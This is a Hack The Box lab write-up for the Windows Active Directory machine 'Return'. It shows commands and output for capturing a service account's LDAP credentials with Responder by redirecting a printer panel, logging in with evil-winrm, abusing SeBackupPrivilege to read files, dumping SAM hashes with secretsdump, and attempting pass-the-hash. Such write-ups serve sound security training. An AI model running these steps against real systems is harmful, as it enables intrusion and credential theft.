---
title: "Return - Writeup"
linkTitle: "Return"
weight: 21
featured: true
platform: "HTB"
name: "Return"
os: "Windows"
difficulty: "Easy"
points: 20
release: "27 Sep 2021"
ip: "10.129.95.241"
# Drop a real avatar at static/img/htb/return.png and uncomment:
# avatar: "/img/htb/return.png"
tags: ["windows", "active-directory", "printer-admin-panel", "responder", "llmnr-poisoning", "ldap-cleartext-credentials", "server-operators", "sebackupprivilege", "secretsdump", "evil-winrm"]
description: "Easy Windows Active Directory box. A printer admin panel's Server Address field can be redirected to an attacker host, leaking the service account's LDAP credentials in cleartext over Responder. Server Operators group membership plus SeBackupPrivilege then bypasses ACLs entirely to read both flags and dump the local SAM."
---

{{< htb name="Return" os="Windows" difficulty="Easy" points="20" release="27 Sep 2021" ip="10.129.95.241" platform="HTB" >}}

## Reconnaissance

```
(root㉿kali)# rustscan -a 10.129.95.241
```
```
Open 10.129.95.241:53
Open 10.129.95.241:80
Open 10.129.95.241:88
Open 10.129.95.241:389
Open 10.129.95.241:445
Open 10.129.95.241:3268
Open 10.129.95.241:5985
```

```
(root㉿kali)# nmap 10.129.95.241 -sCV -p 53,80,88,139,135,445,593,636,3268,5985,9389
```
```
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-title: HTB Printer Admin Panel
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: return.local, Site: Default-First-Site-Name)
3268/tcp open  ldap
Service Info: Host: PRINTER; OS: Windows
```

A full Active Directory stack, Kerberos, LDAP, and a domain name, `return.local`, with the host itself named `PRINTER`.

```
(root㉿kali)# echo "10.129.95.241     return.local" >> /etc/hosts
```

## Enumeration

Port 80 serves a printer management web app.

![HTB Printer Admin Panel home page](/img/htb/return/01-printer-admin-panel.png)

The **Settings** page lets an admin point the panel at a different print server, taking a hostname and LDAP-style credentials as input.

```
Server Address: printer.return.local
Server Port:    389
Username:       svc-printer
Password:       ********
```

Intercepting the update request in Burp shows the field is submitted as a plain `ip` parameter.

![Burp Suite intercepting the settings.php POST request, with the ip=printer.return.local parameter highlighted](/img/htb/return/02-burp-settings-ip-parameter.png)

Swapping that value for the attacker's own IP makes the panel try to authenticate against a host under local control instead of the real LDAP server, exactly the setup LLMNR/NBT-NS poisoning needs.

## Initial Foothold

```
(root㉿kali)# responder -I tun0
```
```
[LDAP] Cleartext Client   : 10.10.11.108
[LDAP] Cleartext Username : return\svc-printer
[LDAP] Cleartext Password : 1edFg43012!!
```

Pointing the Server Address at the attacker's host makes the panel send its configured LDAP bind credentials in cleartext straight to Responder, no hash cracking needed.

```
(root㉿kali)# nxc winrm return.local -u svc-printer -p '1edFg43012!!'
```
```
WINRM 10.129.95.241 5985 PRINTER [+] return.local\svc-printer:1edFg43012!! (Pwn3d!)
```

The leaked credentials work directly over WinRM.

```
(root㉿kali)# evil-winrm -u svc-printer -p '1edFg43012!!' -i return.local
```
```
*Evil-WinRM* PS C:\Users\svc-printer\Documents> whoami /all

GROUP INFORMATION
-----------------
BUILTIN\Server Operators    Alias ...
BUILTIN\Print Operators     Alias ...

PRIVILEGES INFORMATION
----------------------
SeBackupPrivilege    Back up files and directories    Enabled
SeRestorePrivilege   Restore files and directories    Enabled
```

`svc-printer` lands in **Server Operators** with **SeBackupPrivilege** enabled, a combination that bypasses normal file ACLs entirely for read access, no need to escalate further to reach root's files.

```
*Evil-WinRM* PS C:\Users\svc-printer\Desktop> type user.txt
fe325a96832f99581240da9e32cf7497
```

## Privilege Escalation

SeBackupPrivilege lets any file be read regardless of its ACL, as long as the copy happens through a backup-aware operation like `robocopy /b`.

```
*Evil-WinRM* PS C:\windows\temp> robocopy /b C:\users\administrator\desktop C:\programdata\temp
```
```
*Evil-WinRM* PS C:\programdata\temp> dir
-ar---         8/6/2026   3:57 AM             34 root.txt
```

```
*Evil-WinRM* PS C:\programdata\temp> type root.txt
57091970063dca287c00145de21dc81d
```

The flag is read directly off the Administrator's desktop without ever needing a privileged shell, the backup copy flag alone defeats the ACL.

### Extending access: dumping the local SAM

With the same privilege, the registry hives themselves can be backed up and pulled offline for credential extraction.

```
*Evil-WinRM* PS C:\windows\temp> upload /root/OSCP_AD/3_Privilege_Escalation/SeBackupPrivilegeCmdLets.dll
*Evil-WinRM* PS C:\windows\temp> upload /root/OSCP_AD/3_Privilege_Escalation/SeBackupPrivilegeUtils.dll
*Evil-WinRM* PS C:\windows\temp> import-module SeBackupPrivilegeCmdLets.dll
*Evil-WinRM* PS C:\windows\temp> import-module SeBackupPrivilegeUtils.dll

*Evil-WinRM* PS C:\windows\temp> reg save HKLM\SAM C:\temp\SAM
*Evil-WinRM* PS C:\windows\temp> reg save HKLM\SYSTEM C:\temp\SYSTEM
*Evil-WinRM* PS C:\temp> download SAM /tmp/SAM
*Evil-WinRM* PS C:\temp> download SYSTEM /tmp/SYSTEM
```

```
(root㉿kali)# secretsdump.py -sam SAM -system SYSTEM LOCAL
```
```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:34386a771aaca697f447754e4863d38a:::
```

The local Administrator NTLM hash is now in hand. A pass-the-hash attempt over WinRM is worth trying, though it isn't needed since both flags are already read.

```
(root㉿kali)# evil-winrm -u administrator -H 34386a771aaca697f447754e4863d38a -i return.local
```
```
*Evil-WinRM* PS C:\> whoami
Error: An error of type WinRM::WinRMAuthorizationError happened, message is WinRM::WinRMAuthorizationError
```

The hash is valid but the local Administrator account isn't a member of the Remote Management Users group, so WinRM itself rejects the session even with correct credentials, a separate restriction from authentication.

## Lessons learned

- A device management panel that lets an admin point it at another server is worth testing for SSRF-like behavior. Redirecting the "Server Address" to an attacker-controlled host made the app itself leak its configured service credentials over Responder.
- LLMNR/NBT-NS poisoning isn't only for broadcast traffic from browsers, any application that resolves a hostname it was just told to use (here, via a web form) can be redirected the same way.
- Group membership matters as much as explicit privileges. `Server Operators` plus `SeBackupPrivilege` together bypass file ACLs completely, `robocopy /b` reads any file on the system, root flag included, without ever obtaining a SYSTEM or Administrator shell.
- A valid NTLM hash doesn't guarantee a usable session. WinRM separately checks group membership (Remote Management Users or local admins), so pass-the-hash can authenticate correctly and still be rejected at the authorization layer.
